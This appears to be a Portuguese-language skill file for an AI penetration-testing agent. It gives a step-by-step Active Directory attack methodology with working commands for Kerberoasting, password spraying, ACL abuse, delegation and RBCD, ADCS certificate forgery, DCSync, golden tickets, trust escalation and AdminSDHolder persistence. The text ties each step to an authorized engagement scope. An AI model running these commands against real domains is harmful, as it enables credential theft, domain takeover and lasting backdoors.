---
name: active-directory
description: >
  Use para pentest autorizado de domínio Windows: Kerberos, BloodHound, ACL, ADCS,
  trusts, DCSync e password spraying com contas/limites definidos. Para privilégio
  local use privesc-windows; para movimento lateral genérico use post-exploitation.
---

# Active Directory Skill

Metodologia de ataque a **Active Directory**: sair de um acesso qualquer no domínio (um usuário de
baixo privilégio, um hash, até acesso não autenticado à rede) e chegar a `Domain Admin` / `Enterprise
Admin` ou ao comprometimento do domínio inteiro (hash do `krbtgt`). O foco é **o que é específico de
domínio** — Kerberos, ACLs, delegation, ADCS, trusts — e a ordem em que se trabalham. Coleta de
credencial local, pass-the-hash e lateral genérico já vivem em `post-exploitation`, e o
privesc local user→SYSTEM vive em `privesc-windows`; esta skill remete a eles e não os repete.

Regra central: **mapeie antes de atacar.** Em AD o caminho curto quase nunca é força bruta — é um
objeto mal configurado (um SPN, uma ACL, um template de certificado, uma conta com delegation) que o
BloodHound revela em segundos. Colete o grafo cedo e deixe os dados decidirem o vetor.

Confirme em `docs/engagement-contract.md` os domínios, contas e técnicas
permitidos antes de coleta em escala, alterações de ACL, DCSync ou persistência.
Registre cada objeto alterado e sua reversão.

---

## Quando usar e quando não usar

**Use** para trabalho de domínio: enumerar o AD, grafo do BloodHound, ACL e caminhos até grupos
privilegiados, Kerberoast/AS-REP, delegation, ADCS, trusts, DCSync, spraying com limites definidos.

| Não use quando | Vai para |
|---|---|
| Elevar user→SYSTEM num host (serviço, token, UAC), de domínio ou não | `privesc-windows` |
| Impacto no host, credenciais locais, reúso limitado de credencial entre hosts, pass-the-hash e lateral genérico | `post-exploitation` |
| O DC ou a sub-rede do domínio não é roteável a partir do atacante | `pivoting-tunneling` |
| Escopo, domínios ou contas ainda indefinidos | `engagement-recon` |

## Entrada exigida

| Entrada | Se faltar |
|---|---|
| Domínios, contas e técnicas permitidos em `docs/engagement-contract.md` (coleta em escala, alteração de ACL, DCSync e persistência são itens separados) | Pare: volte a `engagement-recon`; campo vazio não autoriza a técnica |
| Rota até o DC (LDAP, Kerberos, SMB) e relógio sincronizado com ele | Sem rota: `pivoting-tunneling`; skew: ver seção 11 |
| Ponto de partida registrado: anônimo, usuário de baixo privilégio, hash ou ticket | Sem credencial, só 3.1; não invente acesso |
| Para spraying: contas permitidas, máximo por conta e janela, política de lockout lida, condição de parada | Não execute spraying (4.3) |
| Para alterar objeto (ACL, SPN, senha, conta de máquina) ou plantar persistência: permissão escrita e reversão definida | Não altere; registre o caminho como identificado e não explorado |

---

## 1. Conceitos mínimos

- **Domínio, floresta, DC.** O *domain controller* (DC) guarda o banco do domínio (`NTDS.dit`) e
  responde autenticação. Um **domínio** é uma fronteira administrativa; uma **floresta** é um conjunto
  de domínios que confiam entre si e compartilham um schema. Comprometer um DC dá o domínio; o
  domínio-raiz da floresta (e o grupo `Enterprise Admins`) dá a floresta.
- **Kerberos (TGT/TGS).** O cliente se autentica ao KDC (no DC) e recebe um **TGT** (Ticket Granting
  Ticket), cifrado com a chave do `krbtgt`. Com o TGT pede ao KDC um **TGS** (service ticket) para um
  serviço específico, identificado por um **SPN**. O TGS é cifrado com a chave (hash) da conta que
  roda o serviço — é isso que torna Kerberoasting possível.
- **NTLM.** Protocolo de desafio-resposta mais antigo, baseado no hash NT. Ainda onipresente; habilita
  pass-the-hash e NTLM relay. Hash NT = chave RC4 do Kerberos daquela conta.
- **SPN (Service Principal Name).** Identifica um serviço no domínio (`MSSQLSvc/host:1433`,
  `HTTP/web01`). Contas de serviço com SPN e senha fraca são o alvo nº 1 de Kerberoasting.
- **Objetos e atributos.** `user`, `computer` (cada máquina é uma conta `NOME$`), `group`, `OU`,
  `GPO`. Atributos úteis: `servicePrincipalName`, `userAccountControl` (flags: não-preauth, delegation
  irrestrita), `msDS-AllowedToDelegateTo`, `msDS-AllowedToActOnBehalfOfOtherIdentity`.
- **ACLs.** Cada objeto tem um DACL com ACEs. Direitos como `GenericAll`, `GenericWrite`, `WriteDacl`,
  `WriteOwner`, `ForceChangePassword`, `AddMember` e `DS-Replication-Get-Changes` são caminhos de
  escalada — não "permissões", e sim vetores. O BloodHound existe para achá-los.
- **Trusts.** Relação de confiança entre domínios/florestas. Intra-floresta é transitiva e geralmente
  explorável até a raiz; inter-floresta tende a ter SID filtering. Ver seção 7.

---

## 2. Ferramentas essenciais

| Ferramenta | Uso principal no domínio |
|---|---|
| `impacket` (`GetUserSPNs.py`, `GetNPUsers.py`, `secretsdump.py`, `ticketer.py`, `getST.py`, `getTGT.py`, `rbcd.py`, `dacledit.py`, `raiseChild.py`) | Kerberoast, AS-REP, DCSync/NTDS, forja de tickets, S4U/RBCD, ACL, child→parent |
| `BloodHound` + `SharpHound` / `bloodhound-python` | Coleta e visualização de caminhos de ataque e trusts |
| `netexec` (`nxc`) / `crackmapexec` | Enumeração em massa, spraying, `--kerberoasting`, `--asreproast`, `--bloodhound`, LAPS, gMSA |
| `Rubeus` | Kerberos no Windows: `kerberoast`, `asreproast`, `asktgt`, `s4u`, `ptt`, `tgtdeleg` |
| `certipy` | ADCS: `find` (enumera ESC1-ESC8), `req`, `auth`, abuso de template/CA |
| `ldapsearch` / `windapsearch.py` | Consultas LDAP cruas e dirigidas (usuários, SPNs, descrições) |
| `kerbrute` | Enumeração de usuários válidos e password spraying via Kerberos (pré-auth) |
| `mimikatz` | DCSync, golden/silver ticket, `sekurlsa::tickets`, pass-the-ticket (Windows) |
| `PowerView` (`powerview.py`) | Enumeração e abuso de ACL/trust em PowerShell (ou via Python no Linux) |
| `evil-winrm` | Shell interativo com usuário/senha ou hash NT |
| `hashcat` / `john` | Quebra offline dos hashes `$krb5tgs$` (modo 13100) e `$krb5asrep$` (18200) |

Instalação típica:
```bash
pipx install impacket
pipx install netexec              # binário `nxc`
pipx install certipy-ad           # binário `certipy`
pipx install bloodhound           # `bloodhound-python`
```

**Estado de verificação (2026-11-26).** `conferido` (opções batem com `--help`, sem execução contra alvo) em Kali Rolling: `netexec` 1.5.1, `impacket` 0.13.1 (no pacote do Kali os binários são `impacket-<nome>`, sem `.py`), `certipy-ad` 5.1.0 (binário `certipy-ad` no pacote do Kali), `bloodhound-python` 1.9.0, `hashcat` 7.1.2, `ldapsearch` 2.6.14, `net`/`rpcclient` (samba 4.25.1), `gpp-decrypt` 0.1. `não instalado` no sistema de conferência: `kerbrute`, `enum4linux-ng`, `windapsearch.py`, `printerbug.py`, `crackmapexec`, `bloodyAD`, `ntpdate`/`rdate`/`faketime`.
`não verificado`: ferramentas Windows (Rubeus, mimikatz, SharpHound, PowerView), os `pipx install` e o efeito de qualquer comando contra alvo. No Kali, `rockyou.txt` vem compactado (`.gz`). Em outro sistema ou versão, confira `--help` antes de usar.

---

## 3. Enumeração do domínio

Objetivo: descobrir nome do domínio, DC, usuários, grupos, SPNs, políticas e, acima de tudo, montar o
grafo do BloodHound. Comece pelo que o seu nível de acesso permite.

### 3.1 Sem credencial (anônimo / null session)

```bash
# Identificação básica do DC
nxc smb 10.10.10.10                              # nome NetBIOS, domínio, SMB signing, build
enum4linux-ng -A 10.10.10.10                     # null session: usuários, grupos, shares, pol
rpcclient -U '' -N 10.10.10.10                   # enumdomusers / querydominfo, se null session abrir
ldapsearch -x -H ldap://10.10.10.10 -s base namingcontexts   # contextos LDAP sem bind

# Enumeração de usuários via Kerberos (não precisa de senha; respostas distinguem user válido)
kerbrute userenum -d corp.local --dc 10.10.10.10 /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```

- **Null session / guest** em SMB ou LDAP frequentemente vaza a lista de usuários e a política de
  senha — insumo para spraying sem lockout.
- **RID cycling** (`nxc smb <dc> -u '' -p '' --rid-brute`) enumera objetos quando o bind anônimo
  limita o resto.
- Sem nenhuma conta, `kerbrute userenum` valida nomes pela diferença de resposta do KDC (pré-auth).

### 3.2 Com credencial (mesmo de baixo privilégio)

Um único usuário de domínio já abre quase toda a enumeração:

```bash
# Visão geral e política de senha (para calibrar spraying)
nxc smb 10.10.10.10 -u user -p 'Senha' --pass-pol
nxc smb 10.10.10.10 -u user -p 'Senha' --users --groups --shares

# LDAP dirigido
nxc ldap 10.10.10.10 -u user -p 'Senha' --kerberoasting kerb.txt   # extrai SPNs direto
nxc ldap 10.10.10.10 -u user -p 'Senha' --asreproast asrep.txt
windapsearch.py --dc-ip 10.10.10.10 -d corp.local -u 'corp\user' -p 'Senha' --da --privileged-users

# LDAP cru: descrições de usuário costumam ter senha em claro
ldapsearch -x -H ldap://10.10.10.10 -D 'user@corp.local' -w 'Senha' \
  -b 'dc=corp,dc=local' '(objectClass=user)' sAMAccountName description
```

### 3.3 Coleta do BloodHound

O grafo é o mapa que decide o vetor. Colete cedo, releia a cada nova credencial.

```bash
# Do Linux, sem tocar no alvo com binário:
bloodhound-python -u user -p 'Senha' -d corp.local -ns 10.10.10.10 -c All --zip
# Via netexec (usa a mesma coleta por LDAP):
nxc ldap 10.10.10.10 -u user -p 'Senha' --bloodhound --collection All --dns-server 10.10.10.10
```

No Windows, com shell no domínio, `SharpHound.exe -c All` (ou o módulo PowerShell
`Invoke-BloodHound -CollectionMethod All`). Importe o `.zip` no BloodHound e rode as queries prontas:
caminhos até `Domain Admins`, "Shortest Path from Owned", sessões, ACLs sobre objetos de alto valor,
contas com delegation.

### 3.4 SYSVOL / GPP (achado clássico de senha)

O share `SYSVOL` é legível por qualquer usuário de domínio. GPP antigos guardavam senhas cifradas com
uma chave AES **pública conhecida** no `groups.xml` (atributo `cpassword`) — decriptável direto:

```bash
nxc smb 10.10.10.10 -u user -p 'Senha' -M gpp_password    # varre SYSVOL e decripta cpassword
# ou manualmente, achando o groups.xml no \\dc\SYSVOL e:
gpp-decrypt '<string cpassword>'
```

---

## 4. Ataques a credenciais Kerberos/NTLM

### 4.1 AS-REP Roasting

**Condição:** contas com a flag `DONT_REQ_PREAUTH` (pré-autenticação Kerberos desabilitada). O KDC
devolve uma resposta AS-REP cifrada com o hash da conta, quebrável offline — **sem precisar de
credencial** se você já tem nomes de usuário válidos.

```bash
# Sem credencial, com lista de usuários:
GetNPUsers.py corp.local/ -usersfile users.txt -no-pass -dc-ip 10.10.10.10 -format hashcat -outputfile asrep.txt
# Com credencial, deixa o próprio LDAP achar as contas vulneráveis:
GetNPUsers.py corp.local/user:'Senha' -request -dc-ip 10.10.10.10
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

### 4.2 Kerberoasting

**Condição:** qualquer usuário de domínio autenticado pode pedir um TGS para qualquer SPN. Se a conta
de serviço (um `user` com SPN) tem senha fraca, o `$krb5tgs$` quebra offline. Alvo preferencial:
contas de serviço que também são membros de grupos privilegiados.

```bash
GetUserSPNs.py corp.local/user:'Senha' -dc-ip 10.10.10.10 -request -outputfile kerb.txt
# ou com nxc (seção 3.2); no Windows: Rubeus.exe kerberoast /outfile:kerb.txt
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule   # hashcat 6.x: best64.rule
```

- **Targeted Kerberoasting:** se você tem `GenericWrite`/`GenericAll` sobre um usuário, adicione-lhe
  um SPN temporário, kerberoast, e remova o SPN — transforma controle de ACL em hash quebrável.
- O `encryption type` importa: contas forçadas a RC4 (`$krb5tgs$23$`) quebram muito mais rápido que
  AES; priorize-as.

### 4.3 Password spraying no domínio (cuidado com lockout)

Use somente contas permitidas nas regras do engajamento. Leia antes a política
de bloqueio, o número máximo de tentativas por conta, a janela e a condição de
parada. Se esses limites não estiverem definidos, não execute spraying.

```bash
# Primeiro leia a política (3.2): threshold e janela de reset definem o ritmo.
kerbrute passwordspray -d corp.local --dc 10.10.10.10 users.txt 'Primavera2025!'
nxc smb 10.10.10.10 -u users.txt -p 'Primavera2025!' --continue-on-success --no-bruteforce
```

- **No máximo o limite acordado por conta e janela**, sempre abaixo do
  `lockoutThreshold` e com margem para tentativas legítimas. Pare no primeiro
  sinal de bloqueio ou quando o objetivo de validação for atingido.
- Padrões que funcionam: `Estação+ano`, nome da empresa, `Welcome1`, senha do GPP reusada, a mesma
  senha achada em qualquer lugar (reúso é regra — ver `post-exploitation`).
- `kerbrute` via Kerberos pré-auth é mais silencioso e não conta como logon falho da mesma forma que
  SMB; ainda assim, respeite o lockout.

---

## 5. Movimentação e escalada no domínio

A partir do grafo do BloodHound e dos achados acima, escolha o caminho mais curto. Os vetores
específicos de domínio são ACL, delegation e DCSync; pass-the-hash/ticket e exec remoto genéricos
ficam em `post-exploitation`.

### 5.1 Abuso de ACL (GenericAll / WriteDacl / etc.)

O BloodHound mostra a ACE e já sugere o abuso. Mapa por direito:

| Direito sobre o objeto | Abuso típico | Como |
|---|---|---|
| `ForceChangePassword` (user) | Trocar a senha da vítima | `net rpc password` / `bloodyAD`; `Set-DomainUserPassword` |
| `GenericAll` / `GenericWrite` (user) | Targeted Kerberoast ou setar senha | Adicionar SPN (4.2) ou trocar senha |
| `GenericAll` / `AddMember` (group) | Entrar num grupo privilegiado | `net rpc group addmem`; `Add-DomainGroupMember` |
| `GenericAll` (computer) | RBCD → tomar a máquina | Escrever `msDS-AllowedToActOnBehalfOf...` (5.2) |
| `WriteDacl` / `WriteOwner` (qualquer) | Reescrever o DACL e se dar `GenericAll` | `dacledit.py` / `owneredit.py`; `Add-DomainObjectAcl` |
| `GenericAll` (GPO) | Executar código em quem a GPO aplica | `pyGPOAbuse` / `SharpGPOAbuse` |

```bash
# Dar a si mesmo DS-Replication rights via WriteDacl (habilita DCSync — ver 5.3):
dacledit.py -action write -rights DCSync -principal attacker -target-dn 'DC=corp,DC=local' \
  corp.local/user:'Senha' -dc-ip 10.10.10.10
# Reset de senha de uma vítima controlada por ForceChangePassword:
net rpc password 'victim' 'NovaSenha123!' -U 'corp.local/user%Senha' -S 10.10.10.10
```

Valide cada aresta do BloodHound antes de confiar nela (seção 11): o grafo pode estar desatualizado ou
o direito pode ser herdado e protegido.

### 5.2 Delegation (unconstrained, constrained, RBCD)

Delegation permite que um serviço aja em nome de um usuário — mal configurada, vira escalada.

- **Unconstrained delegation.** A máquina com a flag `TRUSTED_FOR_DELEGATION` guarda o TGT de quem a
  usa. Se um admin autenticar nela, o TGS/TGT dele fica em memória. Combinada com coerção
  (`PrinterBug`/`PetitPotam`) para forçar o DC a autenticar, dá o TGT do DC.
  ```bash
  # No host com delegation irrestrita, capture tickets:
  Rubeus.exe monitor /interval:5     # ou sekurlsa::tickets no mimikatz
  # Força o DC$ a autenticar de volta (coerção):
  printerbug.py 'corp.local/user:Senha'@DC01 ATTACKERHOST
  ```
- **Constrained delegation.** A conta tem `msDS-AllowedToDelegateTo` para SPNs específicos. Com a
  senha/hash dela, use S4U para pedir um TGS como qualquer usuário (inclusive `Administrator`) para
  aquele serviço:
  ```bash
  getST.py -spn 'cifs/target.corp.local' -impersonate Administrator \
    -dc-ip 10.10.10.10 corp.local/svc_web:'Senha'
  export KRB5CCNAME=Administrator.ccache && psexec.py -k -no-pass target.corp.local
  ```
- **Resource-Based Constrained Delegation (RBCD).** Se você pode escrever
  `msDS-AllowedToActOnBehalfOfOtherIdentity` num computador (ex.: tem `GenericWrite`/`GenericAll`
  sobre ele) e consegue criar uma conta de máquina (atributo `ms-DS-MachineAccountQuota`, padrão 10),
  monta a delegation você mesmo:
  ```bash
  addcomputer.py -computer-name 'EVIL$' -computer-pass 'Pass123!' corp.local/user:'Senha' -dc-ip 10.10.10.10
  rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write corp.local/user:'Senha' -dc-ip 10.10.10.10
  getST.py -spn 'cifs/target.corp.local' -impersonate Administrator -dc-ip 10.10.10.10 'corp.local/EVIL$:Pass123!'
  ```

### 5.3 DCSync

**Condição:** uma conta com `DS-Replication-Get-Changes` + `...-All` (padrão de `Domain Admins`, mas às
vezes delegado a contas comuns, ou obtido via WriteDacl em 5.1). Replica os hashes do AD sem tocar no
disco do DC — inclusive o do `krbtgt`, que dá golden tickets.

```bash
secretsdump.py -just-dc corp.local/admuser:'Senha'@10.10.10.10            # todos os hashes do domínio
secretsdump.py -just-dc-user krbtgt corp.local/admuser:'Senha'@10.10.10.10  # só o krbtgt
# Windows: mimikatz  ->  lsadump::dcsync /domain:corp.local /user:krbtgt
```

DCSync é a prova mais forte de comprometimento de domínio (ver seção 9). O dump do `NTDS.dit` completo
e o uso dos hashes (pass-the-hash em massa) são pós-exploração → `post-exploitation`.

### 5.4 Pass-the-Ticket, Silver e Golden Ticket

- **Pass-the-Ticket (PtT).** Reusar um TGT/TGS já emitido (de coleta, S4U, ou memória):
  ```bash
  export KRB5CCNAME=ticket.ccache && psexec.py -k -no-pass corp.local/admuser@dc01.corp.local
  # Windows: Rubeus.exe ptt /ticket:<base64>   |  mimikatz kerberos::ptt ticket.kirbi
  ```
- **Silver Ticket.** Com o hash **da conta de serviço** (ou da máquina `HOST$`), forje um TGS para
  aquele serviço sem falar com o KDC — acesso ao serviço sem passar pelo DC:
  ```bash
  ticketer.py -nthash <hash_do_servico> -domain-sid <SID> -domain corp.local -spn 'cifs/host' Administrator
  ```
- **Golden Ticket.** Com o hash do **`krbtgt`** (de DCSync), forje um TGT arbitrário — acesso a tudo
  como qualquer usuário, válido até a troca do krbtgt. É persistência de domínio (seção 8):
  ```bash
  ticketer.py -nthash <krbtgt_NT> -domain-sid <SID> -domain corp.local Administrator
  # Windows: mimikatz kerberos::golden /user:Administrator /domain:corp.local /sid:<SID> /krbtgt:<hash> /ptt
  ```

---

## 6. ADCS — Active Directory Certificate Services (Certipy)

ADCS mal configurado é um dos caminhos mais limpos para Domain Admin: um certificate template vulnerável
deixa um usuário comum emitir um certificado que autentica como `Administrator`. Enumere sempre.

```bash
certipy find -u user@corp.local -p 'Senha' -dc-ip 10.10.10.10 -vulnerable -stdout
```

As famílias ESC (por nome, para casar com a saída do `certipy find`):

| ESC | Condição (resumida) | Abuso |
|---|---|---|
| **ESC1** | Template com client-auth + enrollee fornece o SAN | Pedir cert com `-upn administrator@...` e autenticar como ele |
| **ESC2** | Template com EKU "Any Purpose" | Cert serve para qualquer fim, inclusive auth |
| **ESC3** | Template com EKU "Certificate Request Agent" | Emitir em nome de outro principal |
| **ESC4** | ACL fraca sobre o próprio template | Reescrever o template para ficar vulnerável (vira ESC1) |
| **ESC5** | ACL fraca sobre objetos ADCS no AD | Controle de CA/template via objeto |
| **ESC6** | Flag `EDITF_ATTRIBUTESUBJECTALTNAME2` na CA | SAN arbitrário em qualquer template (como ESC1 global) |
| **ESC7** | ACL de CA (`ManageCA`/`ManageCertificates`) | Aprovar pedidos, habilitar flag, emitir |
| **ESC8** | Endpoint de web enrollment HTTP sem proteção | NTLM relay (ex.: coerção do DC$) para emitir cert |

Abuso típico de **ESC1** com Certipy:
```bash
certipy req -u user@corp.local -p 'Senha' -dc-ip 10.10.10.10 -ca 'CORP-CA' \
  -template 'VulnTemplate' -upn 'administrator@corp.local'
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10         # devolve TGT + hash NT do alvo
```

Para **ESC8**, combine coerção (`PetitPotam`/`printerbug`) forçando o `DC$` a autenticar no endpoint
de enrollment via `ntlmrelayx.py -t http://ca/certsrv/certfnsh.asp --adcs`; o cert do DC permite montar
golden/silver tickets. O `certipy find` já indica qual ESC cada template/CA habilita — deixe a
ferramenta classificar antes de escolher.

---

## 7. Trusts e cross-domain

Trusts estendem o comprometimento para além de um único domínio. Enumere-os cedo:

```bash
nxc ldap 10.10.10.10 -u user -p 'Senha' --dc-list    # DCs + trusts; nxc antigo: -M enum_trusts
# Windows/PowerView: Get-DomainTrust ; nltest /domain_trusts
```

- **Intra-floresta (child → parent).** A confiança entre domínios de uma mesma floresta é transitiva.
  Com DA de um domínio-filho, o SID History permite forjar um TGT com o SID de `Enterprise Admins` do
  domínio-pai (o limite de segurança é a floresta, não o domínio):
  ```bash
  raiseChild.py corp.local/childadmin:'Senha'                  # automatiza child -> forest root
  # manual: ticketer.py ... -extra-sid <SID do Enterprise Admins do pai>
  ```
- **Inter-floresta.** A confiança entre florestas costuma ter **SID filtering**, que barra o truque do
  SID History. Ainda assim procure: contas com acesso cruzado, trust key reusada, e caminhos de
  Kerberoasting/foreign group membership que o BloodHound mostra como arestas entre florestas.
- **Trust key.** A chave do trust (obtida via DCSync como `DOMINIO$`) permite forjar tickets inter-realm
  (inter-trust TGT) — conceito análogo ao golden ticket, mas atravessando a confiança.

Valide o tipo de trust (`ParentChild`, `TreeRoot`, `Forest`, `External`) e a direção antes de assumir
que o caminho é explorável.

---

## 8. Persistência de domínio (engajamento autorizado)

Documentada para **limpeza** e só dentro do escopo escrito. Toda técnica abaixo deixa um backdoor real
no domínio — registre criação e remoção no log de engajamento (`post-exploitation`, seção 8) e
reverta ao fim.

- **Golden Ticket.** Com o hash do `krbtgt`, TGTs forjados valem até a **dupla troca** do krbtgt. É
  persistência forte e difícil de limpar: a remediação é girar o krbtgt duas vezes — registre que você
  tem o hash para o cliente poder reagir.
- **DCSync rights.** Conceder `DS-Replication-Get-Changes` a uma conta controlada mantém a capacidade
  de replicar hashes. Remoção: reverter a ACE adicionada (`dacledit.py -action remove`).
- **AdminSDHolder.** O objeto `AdminSDHolder` define o DACL-modelo que o processo SDProp reaplica (a
  cada ~60 min) sobre os grupos protegidos. Adicionar uma ACE ali (ex.: `GenericAll` para sua conta)
  se propaga de volta aos admins mesmo que removam você do grupo. É um backdoor silencioso — **anote a
  ACE exata** para remoção manual, senão o SDProp a perpetua.
- **Outras (conceito, documentar):** Silver tickets por serviço, DSRM password, Skeleton Key — todas
  deixam reentrada; só use com autorização e plano de rollback.

Nunca plante o que não sabe reverter. A remediação de um golden ticket/krbtgt comprometido é dolorosa;
o cliente precisa saber que precisa dela.

---

## 9. Critério de saída

Saia quando o objetivo do contrato foi atingido ou todo caminho do grafo dentro do escopo tem um dos
vereditos abaixo, com comando e resposta registrados; se o pedido era só mapear, pule o passo 2 do
fluxo e entregue a lista de caminhos, cada aresta conferida por leitura do objeto, sem explorá-la
(segue para `report-retest`, ou volta aqui se a exploração for autorizada). Em qualquer caso: cada objeto
alterado e cada persistência têm reversão executada e conferida, ou pendência entregue ao cliente
(ex.: hash do `krbtgt` em mãos). Pare antes disso em lockout, instabilidade ou fim da janela.

- **Credencial de domínio comprovada:** o usuário/hash autenticou de fato (`nxc ... (Pwn3d!)`, shell,
  TGT emitido) — registre o comando e a resposta. Hash coletado e não validado não é veredito.
- **Escalada de privilégio no domínio:** execução ou acesso obtido como membro de um grupo
  privilegiado (`Domain Admins`, `Enterprise Admins`, ou admin local do DC), com prova (`whoami /groups`
  no destino, ou DCSync bem-sucedido).
- **Domínio comprometido:** hash do `krbtgt` ou do `Administrator` do domínio em mãos (via DCSync,
  NTDS, golden path do ADCS) — a prova mais forte em AD.
- **Floresta comprometida:** acesso ao domínio-raiz / `Enterprise Admins`, via trust intra-floresta ou
  ADCS na floresta.
- **Caminho descartado:** um vetor (um SPN, uma ACL, um template) foi testado e **não** cede, com
  evidência — "o template não é ESC1 porque o enrollee não fornece SAN", não "não deu". Volte ao grafo
  e tome a próxima aresta mais curta.

---

## 10. Fluxo resumido

1. **Enumere** conforme o acesso (seção 3): null session/kerbrute se anônimo; LDAP + SYSVOL/GPP +
   BloodHound assim que tiver uma credencial. O grafo decide o resto.
2. **Credenciais Kerberos** (seção 4): AS-REP roast dos sem-preauth, Kerberoast dos SPNs, spraying
   calibrado pela política de senha. Quebre offline.
3. **Leia o BloodHound** (seção 5.1): há caminho por ACL, delegation ou grupo até um alvo privilegiado?
   Tome a aresta mais curta e valide-a.
4. **Escale** pelo vetor de domínio: ACL (5.1) → delegation (5.2) → ADCS (seção 6) → DCSync (5.3). Use
   PtT/silver/golden (5.4) conforme o material obtido.
5. **Comprometeu o domínio?** Avalie **trusts** (seção 7) para expandir à floresta ou a domínios
   vizinhos.
6. Plantou persistência de domínio (seção 8)? **Registre e reverta** ao fim.

## Próxima skill

- Prova de impacto, credenciais em massa, pass-the-hash, loot e lateral genérico: `post-exploitation`.
- SYSTEM local num host do caminho: `privesc-windows`. Rede interna isolada: `pivoting-tunneling`. Nenhuma aresta cede e a enumeração "acabou": `progression`.
- Vereditos e reversões registrados: `report-retest`.

---

## 11. Armadilhas e erros comuns

- **Lockout em spraying.** Uma senha errada demais por conta bloqueia usuários reais e queima o
  engajamento. Leia `--pass-pol` primeiro, uma tentativa por ciclo, deixe margem. Nunca `rockyou.txt`
  inteiro contra uma conta de domínio.
- **Clock skew no Kerberos.** O KDC exige relógio sincronizado (padrão ±5 min). `KRB_AP_ERR_SKEW` =
  sincronize com o DC antes de tudo: `ntpdate 10.10.10.10` ou `faketime` / `rdate`. Metade dos "o
  Kerberos não funciona" é skew, não configuração.
- **SharpHound é barulhento.** A coleta `All` toca muito LDAP e sessões — em engajamento com blue team,
  prefira coleta por métodos mais específicos e horário combinado; registre que rodou.
- **Confiar no BloodHound sem validar.** O grafo pode estar velho (uma ACE já removida, um usuário já
  sem sessão) ou mostrar um direito herdado que não se aplica. Confirme a aresta (consulte o objeto,
  teste o direito) antes de queimar barulho num caminho que não existe mais.
- **Kerberoast de conta sem senha fraca.** Nem todo SPN cede: contas de máquina (`HOST$`) e gMSA têm
  senha aleatória de 120+ bits — não gaste GPU nelas; foque em `user` com SPN.
- **Ignorar o encryption type.** Hash `$krb5tgs$23$` (RC4) quebra ordens de magnitude mais rápido que
  AES (`$...$17$/$18$`). Priorize RC4; se só houver AES, reavalie se vale o custo.
- **Esquecer que a floresta é o limite.** Comprometer um domínio-filho não é o fim: via SID History o
  caminho até `Enterprise Admins` costuma estar aberto (seção 7). E inter-floresta, o SID filtering
  pode barrar — teste, não assuma.
- **Deixar persistência plantada.** Golden ticket, ACE em AdminSDHolder e DCSync rights são backdoors
  reais; sem registro e rollback viram incidente para o cliente.

---

## 12. Referências

- [HackTricks — Active Directory Methodology](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology)
- [The Hacker Recipes — Active Directory](https://www.thehacker.recipes/ad/)
- [ired.team — Active Directory & Kerberos Abuse](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse)
- [impacket — exemplos (GetUserSPNs, GetNPUsers, secretsdump, ticketer, getST, rbcd)](https://github.com/fortra/impacket)
- [BloodHound / SharpHound — docs](https://bloodhound.readthedocs.io/)
- [Certipy — ADCS (ESC1-ESC8)](https://github.com/ly4k/Certipy) e [SpecterOps — Certified Pre-Owned](https://posts.specterops.io/certified-pre-owned-d95910965cd2)
- [harmj0y / SpecterOps — Kerberoasting, Delegation, ACLs](https://blog.harmj0y.net/) e [Rubeus](https://github.com/GhostPack/Rubeus)
- [NetExec (sucessor do CrackMapExec)](https://www.netexec.wiki/) e [kerbrute](https://github.com/ropnop/kerbrute)
- [PayloadsAllTheThings — Active Directory Attack](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md)
- Skills correlatas: `post-exploitation` (credential dumping, pass-the-hash/ticket, lateral e
  persistência genérica), `privesc-windows` (user→SYSTEM local), `pivoting-tunneling`
  (rede interna/segmentada), `progression` (destravar quando a enumeração "acaba").
